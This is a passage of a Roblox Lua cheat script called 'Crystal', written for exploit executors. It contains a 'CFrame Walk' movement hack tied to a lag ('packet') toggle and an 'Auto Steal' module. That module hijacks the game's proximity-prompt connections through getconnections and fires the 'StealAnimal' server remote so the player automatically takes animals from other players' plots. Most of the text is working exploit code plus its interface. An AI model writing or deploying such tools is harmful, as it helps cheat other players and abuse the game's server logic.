    -- No clamp: drag freely anywhere on screen
end)

UIS.InputEnded:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
        if dragState then
            dragState = nil
            saveConfig()
        end
    end
end)



pcall(function()
    local cam = workspace.CurrentCamera
    if cam then
        cam:GetPropertyChangedSignal("ViewportSize"):Connect(function()
            task.defer(function() clampToViewport(Root) end)
        end)
    end
end)

-- Pulse stroke
task.spawn(function()
    while gui.Parent do
        local t = tick()
        local pulse = 0.5 + 0.5 * math.sin(t * 2.5)
        mainStroke.Transparency = 0.06 + 0.12 * pulse
        settingsStroke.Transparency = 0.08 + 0.14 * pulse
        if lagging then
            powerStroke.Transparency = 0.02 + 0.16 * pulse
        end
        task.wait(0.05)
    end
end)

-- ============================================================
-- CFrame Walk (kept, integrated into settings)
-- ============================================================
do
    local WALK_CONFIG_FILE = "Crystal_CFrameWalk_Config.json"
    local walkCfg = {
        studs = 8,
        delay = 0.1,
        keybind = "RightShift",
        withPacket = false,
    }

    if readfile and isfile and isfile(WALK_CONFIG_FILE) then
        local ok, saved = pcall(function()
            return HttpService:JSONDecode(readfile(WALK_CONFIG_FILE))
        end)
        if ok and type(saved) == "table" then
            if saved.studs ~= nil then walkCfg.studs = saved.studs end
            if saved.delay ~= nil then walkCfg.delay = saved.delay end
            if saved.keybind ~= nil then walkCfg.keybind = saved.keybind end
            if saved.withPacket ~= nil then walkCfg.withPacket = saved.withPacket == true end
        end
    end

    walkCfg.studs = tonumber(walkCfg.studs)
    if not (walkCfg.studs and walkCfg.studs > 0 and walkCfg.studs < math.huge) then
        walkCfg.studs = 8
    end
    walkCfg.delay = tonumber(walkCfg.delay)
    if not (walkCfg.delay and walkCfg.delay > 0 and walkCfg.delay < math.huge) then
        walkCfg.delay = 0.1
    end
    if type(walkCfg.keybind) ~= "string" or walkCfg.keybind == "" then
        walkCfg.keybind = "RightShift"
    end

    local function resolveWalkKey(name)
        local ok, key = pcall(function() return Enum.KeyCode[name] end)
        if ok and key and key ~= Enum.KeyCode.Unknown then
            return key
        end
        return nil
    end

    local walkKey = resolveWalkKey(walkCfg.keybind)
    if not walkKey then
        walkCfg.keybind = "RightShift"
        walkKey = Enum.KeyCode.RightShift
    end

    local function saveWalkSettings()
        pcall(function()
            if not writefile then return end
            writefile(WALK_CONFIG_FILE, HttpService:JSONEncode({
                studs = walkCfg.studs,
                delay = walkCfg.delay,
                keybind = walkCfg.keybind,
                withPacket = walkCfg.withPacket,
            }))
        end)
    end

    local studsBox = walkInput("WalkStudsBox", 14, 90, tostring(walkCfg.studs))
    local delayBox = walkInput("WalkDelayBox", 112, 90, tostring(walkCfg.delay))
    local walkKeyBox = walkKeyButton(210, 116, walkCfg.keybind)

    local function walkToggleButton(name, x, width)
        local button = Instance.new("TextButton")
        button.Name = name
        button.Size = UDim2.fromOffset(width, 30)
        button.Position = UDim2.fromOffset(x, 206)
        button.BackgroundColor3 = INPUT_BG_2
        button.BorderSizePixel = 0
        button.Text = ""
        button.TextColor3 = ACCENT
        button.Font = Enum.Font.GothamBold
        button.TextSize = 11
        button.AutoButtonColor = false
        button.ZIndex = 63
        button.Parent = Settings
        corner(button, 7)
        stroke(button, ACCENT, 1.1, 0.25)
        return button
    end

    local manualButton = walkToggleButton("WalkManualBtn", 14, 150)
    local walkButton = walkToggleButton("WalkWithPacketBtn", 174, 152)

    local walkActive = false
    local walkStartedBy = nil
    local walkRunId = 0
    local savedHumanoid = nil
    local savedWalkSpeed = nil

    local function restoreWalkSpeed()
        local hum, speed = savedHumanoid, savedWalkSpeed
        savedHumanoid = nil
        savedWalkSpeed = nil
        if hum and hum.Parent and speed ~= nil and hum.WalkSpeed == 0 then
            hum.WalkSpeed = speed
        end
    end

    local walkCastParams = RaycastParams.new()
    walkCastParams.FilterType = Enum.RaycastFilterType.Exclude
    walkCastParams.RespectCanCollide = true
    walkCastParams.IgnoreWater = true
    local WALL_CLEARANCE = 0.05
    local MAX_CAST_DISTANCE = 1000

    local function supportRadius(frame, size, normal)
        local n = frame:VectorToObjectSpace(normal)
        return 0.5 * (math.abs(n.X) * size.X + math.abs(n.Y) * size.Y + math.abs(n.Z) * size.Z)
    end

    local function safeWalkDelta(character, root, direction)
        local requested = direction * walkCfg.studs
        local distance = requested.Magnitude
        if distance <= 0 then return Vector3.new(0, 0, 0) end
        local unit = requested / distance
        distance = math.min(distance, MAX_CAST_DISTANCE)
        local castDirection = unit * distance
        local allowed = distance

        walkCastParams.FilterDescendantsInstances = { character }
        pcall(function() walkCastParams.CollisionGroup = root.CollisionGroup end)

        local bodyParts = { root }
        local torso = character:FindFirstChild("UpperTorso") or character:FindFirstChild("Torso")
        local head = character:FindFirstChild("Head")
        if torso and torso:IsA("BasePart") then bodyParts[#bodyParts + 1] = torso end
        if head and head:IsA("BasePart") then bodyParts[#bodyParts + 1] = head end

        for _, part in ipairs(bodyParts) do
            local frame = part.CFrame
            local fullSize = part.Size
            local castSize = fullSize * 0.98
            local hit = workspace:Blockcast(frame, castSize, castDirection, walkCastParams)
            if hit then
                local approach = math.max(0.001, -unit:Dot(hit.Normal))
                local inset = supportRadius(frame, fullSize, hit.Normal) - supportRadius(frame, castSize, hit.Normal)
                local safeDistance = hit.Distance - (inset + WALL_CLEARANCE) / approach
                allowed = math.min(allowed, math.max(0, safeDistance))
            end

            local rayHit = workspace:Raycast(frame.Position, castDirection, walkCastParams)
            if rayHit then
                local approach = math.max(0.001, -unit:Dot(rayHit.Normal))
                local clearance = supportRadius(frame, fullSize, rayHit.Normal) + WALL_CLEARANCE
                local safeDistance = rayHit.Distance - clearance / approach
                allowed = math.min(allowed, math.max(0, safeDistance))
            end
            if allowed <= 0 then break end
        end
        return unit * allowed
    end

    local function walkStep()
        local character = LP.Character
        local hum = character and character:FindFirstChildOfClass("Humanoid")
        local root = character and character:FindFirstChild("HumanoidRootPart")
        if not (hum and root and hum.Health > 0) then
            restoreWalkSpeed()
            return
        end
        local direction = hum.MoveDirection
        if direction.Magnitude > 0 then
            if savedHumanoid ~= hum then
                restoreWalkSpeed()
                savedHumanoid = hum
                savedWalkSpeed = hum.WalkSpeed
            elseif hum.WalkSpeed ~= 0 then
                savedWalkSpeed = hum.WalkSpeed
            end
            hum.WalkSpeed = 0
            local delta = safeWalkDelta(character, root, direction)
            root.CFrame = root.CFrame + delta
        else
            restoreWalkSpeed()
        end
    end

    local function paintWalk()
        if not gui.Parent then return end
        local state = walkActive and "ACTIVE" or "OFF"
        walkStatus.Text = "CFrame Walk  ·  " .. state
        manualButton.Text = "CFrame: " .. (walkActive and "Off" or "Activate")
        manualButton.BackgroundColor3 = walkActive and ACCENT or INPUT_BG_2
        manualButton.TextColor3 = walkActive and DARK_TEXT or ACCENT
        walkButton.Text = "With Packet: " .. (walkCfg.withPacket and "Off" or "Activate")
        walkButton.BackgroundColor3 = walkCfg.withPacket and ACCENT or INPUT_BG_2
        walkButton.TextColor3 = walkCfg.withPacket and DARK_TEXT or ACCENT
    end

    local function setWalkActive(enabled, source)
        local wanted = gui.Parent ~= nil and enabled == true
        if wanted ~= walkActive then
            walkActive = wanted
            walkStartedBy = wanted and source or nil
            walkRunId = walkRunId + 1
            local currentRun = walkRunId
            if wanted then
                task.spawn(function()
                    while walkActive and walkRunId == currentRun and gui.Parent do
                        local ok = pcall(walkStep)
                        if not ok then restoreWalkSpeed() end
                        task.wait(walkCfg.delay)
                    end
                end)
            else
                restoreWalkSpeed()
            end
        end
        paintWalk()
    end

    local function toggleManualWalk()
        setWalkActive(not walkActive, "manual")
    end

    local function togglePacketLink()
        walkCfg.withPacket = not walkCfg.withPacket
        if walkCfg.withPacket and lagging then
            setWalkActive(true, "packet")
        elseif not walkCfg.withPacket and walkStartedBy == "packet" then
            setWalkActive(false, "packet")
        else
            paintWalk()
        end
        saveWalkSettings()
    end

    local function acceptNumber(box, key)
        local value = tonumber(box.Text)
        if value and value > 0 and value < math.huge then
            walkCfg[key] = value
        end
        box.Text = tostring(walkCfg[key])
        saveWalkSettings()
    end

    studsBox.FocusLost:Connect(function() acceptNumber(studsBox, "studs") end)
    delayBox.FocusLost:Connect(function() acceptNumber(delayBox, "delay") end)

    local walkListeningForKey = false
    walkKeyBox.MouseButton1Click:Connect(function()
        if walkListeningForKey then return end
        walkListeningForKey = true
        walkKeyBox.Text = "Press a key..."
        walkKeyBox.TextSize = 11
    end)

    UIS.InputBegan:Connect(function(input)
        if not walkListeningForKey then return end
        local keyboard = input.UserInputType == Enum.UserInputType.Keyboard
        local pad = isGamepadInput(input)
        if (keyboard or pad) and input.KeyCode ~= Enum.KeyCode.Unknown then
            local name = input.KeyCode.Name
            local key = resolveWalkKey(name)
            if key then
                walkCfg.keybind = name
                walkKey = key
                walkListeningForKey = false
                walkKeyBox.Text = walkCfg.keybind
                walkKeyBox.TextSize = (#walkCfg.keybind > 10) and 10 or 12
                saveWalkSettings()
            end
        end
    end)

    manualButton.MouseButton1Click:Connect(toggleManualWalk)
    walkButton.MouseButton1Click:Connect(togglePacketLink)

    local lastPacketState = lagging
    local heartbeatConn = RunService.Heartbeat:Connect(function()
        if not gui.Parent then
            if walkActive then
                walkActive = false
                walkStartedBy = nil
                restoreWalkSpeed()
            end
            return
        end
        if lagging ~= lastPacketState then
            lastPacketState = lagging
            if walkCfg.withPacket then setWalkActive(lagging, "packet") end
        end
    end)

    local inputConn = UIS.InputBegan:Connect(function(input, gameProcessed)
        if gameProcessed or listeningForKey then return end
        if input.UserInputType ~= Enum.UserInputType.Keyboard then return end
        if input.KeyCode == walkKey and input.KeyCode ~= toggleKey then
            toggleManualWalk()
        end
    end)

    gui.Destroying:Connect(function()
        heartbeatConn:Disconnect()
        inputConn:Disconnect()
        walkActive = false
        walkStartedBy = nil
        walkRunId = walkRunId + 1
        restoreWalkSpeed()
    end)

    if walkCfg.withPacket and lagging then
        setWalkActive(true, "packet")
    else
        paintWalk()
    end
    saveWalkSettings()
end

-- ============================================================
-- Crystal Auto Steal
-- Steal logic is carried over unchanged from MVP_Auto_Steal.lua
-- (only names changed). The window is rebuilt in the Crystal style,
-- attached above the main window, and locked together with it by the
-- lock button of the main window.
-- ============================================================
do
    local STEAL_H = 72

    local Steal = {
        Enabled = false,
        Radius = 61,
        TriggerRadius = 14,
        Duration = 1.3,
        Mode = "NX1",
        Data = {},
    }

    local isStealing = false
    local stopTime = 0.96
    local stopRadius = 9
    local conn = nil
    local fill, pct

    local function isMyPlot(name)
        local plot = workspace:FindFirstChild("Plots") and workspace.Plots:FindFirstChild(name)
        if not plot then return false end
        local sign = plot:FindFirstChild("PlotSign")
        local yb = sign and sign:FindFirstChild("YourBase")
        return yb and yb:IsA("BillboardGui") and yb.Enabled
    end

    local function findNearest()
        local root = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
        if not root then return end
        local plots = workspace:FindFirstChild("Plots")
        if not plots then return end

        local best, bestDist, bestName = nil, math.huge, nil
        for _, plot in ipairs(plots:GetChildren()) do
            if isMyPlot(plot.Name) then continue end
            local pods = plot:FindFirstChild("AnimalPodiums")
            if not pods then continue end
            for _, pod in ipairs(pods:GetChildren()) do
                pcall(function()
                    local spawn = pod.Base and pod.Base:FindFirstChild("Spawn")
                    if spawn then
                        local dist = (spawn.Position - root.Position).Magnitude
                        if dist < bestDist and dist <= Steal.TriggerRadius then
                            local att = spawn:FindFirstChild("PromptAttachment")
                            if att then
                                for _, c in ipairs(att:GetChildren()) do
                                    if c:IsA("ProximityPrompt") and c.ActionText and c.ActionText:find("Steal") then
                                        best, bestDist, bestName = c, dist, pod.Name
                                        break
                                    end
                                end
                            end
                        end
                    end
                end)
            end
        end
        return best, bestName
    end

    local function doSteal(prompt, name)
        if isStealing then return end
        if not Steal.Data[prompt] then
            Steal.Data[prompt] = {hold = {}, trigger = {}, ready = true}
            pcall(function()
                if getconnections then
                    for _, c in ipairs(getconnections(prompt.PromptButtonHoldBegan)) do
                        if c.Function then table.insert(Steal.Data[prompt].hold, c.Function) end
                    end
                    for _, c in ipairs(getconnections(prompt.Triggered)) do
                        if c.Function then table.insert(Steal.Data[prompt].trigger, c.Function) end
                    end
                end
            end)
        end

        local data = Steal.Data[prompt]
        if not data.ready then return end
        data.ready = false
        isStealing = true

        task.spawn(function()
            for _, f in ipairs(data.hold) do task.spawn(f) end
            local start = tick()
            local stopAt = Steal.Mode == "NX2" and 0.80 or 0.90
            local fired = false

            while isStealing and Steal.Enabled do
                local t = tick() - start
                if t >= stopTime then break end
                local p = math.clamp(t / Steal.Duration, 0, 1)
                if fill then fill.Size = UDim2.new(p, 0, 1, 0) end
                if pct then pct.Text = math.floor(p * 100) .. "%" end
                if not prompt.Parent then break end
                local hrp = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
                if hrp and (hrp.Position - prompt.Parent.Parent.Position).Magnitude > Steal.Radius then break end
                task.wait()
            end

            if fill then fill.Size = UDim2.new(stopAt, 0, 1, 0) end
            if pct then pct.Text = math.floor(stopAt * 100) .. "%" end

            local t2 = tick()
            while isStealing and Steal.Enabled do
                if tick() - t2 > 2.2 then
                    data.ready = true
                    isStealing = false
                    if fill then fill.Size = UDim2.new(0,0,1,0) end
                    if pct then pct.Text = "0%" end
                    local np, nn = findNearest()
                    if np then doSteal(np, nn) end
                    return
                end
                if not prompt.Parent then break end
                local hrp = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
                if hrp then
                    local d = (hrp.Position - prompt.Parent.Parent.Position).Magnitude
                    if d <= stopRadius then break end
                    if d > Steal.Radius then
                        data.ready = true
                        isStealing = false
                        if fill then fill.Size = UDim2.new(0,0,1,0) end
                        if pct then pct.Text = "0%" end
                        return
                    end
                end
                task.wait()
            end

            if isStealing and Steal.Enabled then
                local fs = tick()
                local fd = math.max(Steal.Duration - stopTime, 0.05)
                while true do
                    local fp = math.clamp((tick() - fs) / fd, 0, 1)
                    if fill then fill.Size = UDim2.new(stopAt + fp * (1 - stopAt), 0, 1, 0) end
                    if pct then pct.Text = math.floor((stopAt + fp * (1 - stopAt)) * 100) .. "%" end
                    if fp >= 1 and not fired then
                        fired = true
                        pcall(function()
                            for _, f in ipairs(data.trigger) do task.spawn(f) end
                            local r = RS:FindFirstChild("StealAnimal")
                            if r and name then r:FireServer(name) end
                            if prompt then prompt:Fire() end
                        end)
                        break
                    end
                    task.wait()
                end
            end

            if fill then fill.Size = UDim2.new(0,0,1,0) end
            if pct then pct.Text = "0%" end
            data.ready = true
            isStealing = false
        end)
    end

    local function stealStart()
        if conn then return end
        conn = RunService.Heartbeat:Connect(function()
            if not Steal.Enabled or isStealing then return end
            local root = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
            if not root then return end
            local p, n = findNearest()
            if p then doSteal(p, n) end
        end)
    end

    local function stealStop()
        if conn then conn:Disconnect() conn = nil end
        isStealing = false
        if fill then TweenService:Create(fill, TweenInfo.new(0.2), {Size = UDim2.new(0,0,1,0)}):Play() end
        if pct then pct.Text = "0%" end
    end

    -- Panel: attached above Main inside Root, so it moves, scales and locks with it
    local StealPanel = Instance.new("Frame")
    StealPanel.Name = "AutoStealPanel"
    StealPanel.Size = UDim2.fromOffset(MAIN_W, STEAL_H)
    StealPanel.Position = UDim2.fromOffset(0, -(STEAL_H - 2))
    StealPanel.BackgroundColor3 = PANEL_BG
    StealPanel.BorderSizePixel = 0
    StealPanel.ClipsDescendants = true
    StealPanel.Active = true
    StealPanel.Visible = false
    StealPanel.ZIndex = 49
    StealPanel.Parent = Root
    corner(StealPanel, 16)

    local stealGrad = Instance.new("UIGradient")
    stealGrad.Color = ColorSequence.new({
        ColorSequenceKeypoint.new(0, PANEL_TOP),
        ColorSequenceKeypoint.new(1, PANEL_BOT),
    })
    stealGrad.Rotation = 90
    stealGrad.Parent = StealPanel

    local stealStroke = stroke(StealPanel, ACCENT, 1.6, 0.1)

    local gem = Instance.new("Frame")
    gem.Name = "Gem"
    gem.Size = UDim2.fromOffset(9, 9)
    gem.AnchorPoint = Vector2.new(0.5, 0.5)
    gem.Position = UDim2.fromOffset(20, 17)
    gem.Rotation = 45
    gem.BackgroundColor3 = ACCENT
    gem.BorderSizePixel = 0
    gem.ZIndex = 53
    gem.Parent = StealPanel
    corner(gem, 2)
    stroke(gem, ACCENT_LT, 1, 0.35)

    local stealTitle = Instance.new("TextLabel")
    stealTitle.Name = "TitleLabel"
    stealTitle.Size = UDim2.fromOffset(170, 18)
    stealTitle.Position = UDim2.fromOffset(34, 8)
    stealTitle.BackgroundTransparency = 1
    stealTitle.Text = "AUTO STEAL"
    stealTitle.Font = TITLE_FONT
    stealTitle.TextSize = 13
    stealTitle.TextColor3 = WHITE
    stealTitle.TextXAlignment = Enum.TextXAlignment.Left
    stealTitle.ZIndex = 53
    stealTitle.Parent = StealPanel

    local stealTitleGrad = Instance.new("UIGradient")
    stealTitleGrad.Color = ColorSequence.new({
        ColorSequenceKeypoint.new(0, ACCENT_LT),
        ColorSequenceKeypoint.new(1, ACCENT),
    })
    stealTitleGrad.Parent = stealTitle

    local stealSub = Instance.new("TextLabel")
    stealSub.Name = "SubLabel"
    stealSub.Size = UDim2.fromOffset(220, 12)
    stealSub.Position = UDim2.fromOffset(34, 27)
    stealSub.BackgroundTransparency = 1
    stealSub.Text = "trigger " .. tostring(Steal.TriggerRadius) .. "  ·  reach " .. tostring(Steal.Radius)
    stealSub.Font = Enum.Font.GothamMedium
    stealSub.TextSize = 10
    stealSub.TextColor3 = DIM
    stealSub.TextXAlignment = Enum.TextXAlignment.Left
    stealSub.ZIndex = 53
    stealSub.Parent = StealPanel

    local barBg = Instance.new("Frame")
    barBg.Name = "ProgressTrack"
    barBg.Size = UDim2.fromOffset(318, 14)
    barBg.Position = UDim2.fromOffset(14, 46)
    barBg.BackgroundColor3 = INPUT_BG_2
    barBg.BorderSizePixel = 0
    barBg.ClipsDescendants = true
    barBg.ZIndex = 52
    barBg.Parent = StealPanel
    cornerFull(barBg)
    stroke(barBg, ACCENT_DIM, 1.2, 0.2)

    fill = Instance.new("Frame")
    fill.Name = "ProgressFill"
    fill.Size = UDim2.new(0, 0, 1, 0)
    fill.BackgroundColor3 = WHITE
    fill.BorderSizePixel = 0
    fill.ZIndex = 53
    fill.Parent = barBg
    cornerFull(fill)

    local fillGrad = Instance.new("UIGradient")
    fillGrad.Color = ColorSequence.new({
        ColorSequenceKeypoint.new(0, ACCENT_DIM),
        ColorSequenceKeypoint.new(0.5, ACCENT_LT),
        ColorSequenceKeypoint.new(1, ACCENT),
    })
    fillGrad.Parent = fill

    local glints = {}
    for i = 1, 3 do
        local g = Instance.new("Frame")
        g.Name = "Glint" .. i
        g.Size = UDim2.fromOffset(5, 5)
        g.AnchorPoint = Vector2.new(0.5, 0.5)
        g.Position = UDim2.fromScale(0, 0.5)
        g.Rotation = 45
        g.BackgroundColor3 = WHITE
        g.BorderSizePixel = 0
        g.ZIndex = 55
        g.Parent = barBg
        glints[i] = g
    end

    pct = Instance.new("TextLabel")
    pct.Name = "PercentLabel"
    pct.Size = UDim2.fromOffset(46, 18)
    pct.Position = UDim2.fromOffset(340, 44)
    pct.BackgroundTransparency = 1
    pct.Text = "0%"
    pct.Font = Enum.Font.GothamBlack
    pct.TextSize = 13
    pct.TextColor3 = ACCENT_LT
    pct.TextXAlignment = Enum.TextXAlignment.Left
    pct.ZIndex = 53
    pct.Parent = StealPanel

    local stealStatus = Instance.new("TextLabel")
    stealStatus.Name = "StatusLabel"
    stealStatus.Size = UDim2.fromOffset(90, 16)
    stealStatus.Position = UDim2.fromOffset(MAIN_W - 14 - 90, 9)
    stealStatus.BackgroundTransparency = 1
    stealStatus.Text = "ACTIVE"
    stealStatus.Font = Enum.Font.GothamBlack
    stealStatus.TextSize = 11
    stealStatus.TextColor3 = ACCENT_LT
    stealStatus.TextXAlignment = Enum.TextXAlignment.Right
    stealStatus.ZIndex = 53
    stealStatus.Parent = StealPanel

    -- "Auto Steal" button next to Activate in the main window
    local StealBtn = Instance.new("TextButton")
    StealBtn.Name = "StealBtn"
    StealBtn.Size = UDim2.fromOffset(150, 54)
    StealBtn.Position = UDim2.fromOffset(236, 108)
    StealBtn.BackgroundColor3 = INPUT_BG
    StealBtn.Text = "Auto Steal"
    StealBtn.Font = Enum.Font.GothamBlack
    StealBtn.TextSize = 17
    StealBtn.TextColor3 = ACCENT
    StealBtn.AutoButtonColor = false
    StealBtn.BorderSizePixel = 0
    StealBtn.ZIndex = 55
    StealBtn.Parent = Main
    corner(StealBtn, 16)
    local stealBtnStroke = stroke(StealBtn, ACCENT, 2, 0.3)

    local function paintStealBtn()
        local on = Steal.Enabled
        tw(StealBtn, {
            BackgroundColor3 = on and ACCENT or INPUT_BG,
            TextColor3 = on and DARK_TEXT or ACCENT,
        }, 0.16)
        stealBtnStroke.Transparency = on and 0.05 or 0.3
    end

    -- One button does everything: press to show the panel and start stealing,
    -- press again to hide the panel and stop.
    local function setStealEnabled(enabled)
        enabled = enabled == true
        if enabled == Steal.Enabled then return end
        Steal.Enabled = enabled
        StealPanel.Visible = enabled
        if enabled then
            stealStart()
        else
            stealStop()
        end
        paintStealBtn()
    end

    StealBtn.MouseButton1Click:Connect(function()
        setStealEnabled(not Steal.Enabled)
    end)

    -- Dragging goes through the shared handle, which respects the lock of the main window
    addDragHandle(StealPanel)
    addDragHandle(stealTitle)
    addDragHandle(stealSub)
    addDragHandle(stealStatus)

    task.spawn(function()
        while gui.Parent do
            if StealPanel.Visible then
                local t = tick()
                local pulse = 0.5 + 0.5 * math.sin(t * 2.5)
                stealStroke.Transparency = 0.08 + 0.14 * pulse
                fillGrad.Offset = Vector2.new(0.35 * math.sin(t * 1.6), 0)
                for i, g in ipairs(glints) do
                    local x = (t * 0.18 + (i - 1) / 3) % 1
                    g.Position = UDim2.fromScale(x, 0.5)
                    g.BackgroundTransparency = 1 - 0.8 * math.sin(math.pi * x)
                end
            end
            task.wait(0.03)
        end
    end)

    gui.Destroying:Connect(function()
        Steal.Enabled = false
        pcall(stealStop)
    end)

    paintStealBtn()
end

-- Init
task.defer(function()
    restorePositions()
    refreshLock()
    applyKeybind(cfg.keybind)
    updatePower()
    refreshSizeLabels()
    paintPowerBtn()
    MainScale.Scale = cfg.scale
    if cfg.settingsOpen then
        setSettingsOpen(true)
    end
    -- No initial clamp: allow free positioning
    print("[Crystal] ready · purple/obsidian · key=" .. toggleKeyName .. " · scale=" .. tostring(cfg.scale))
end)

end, ...)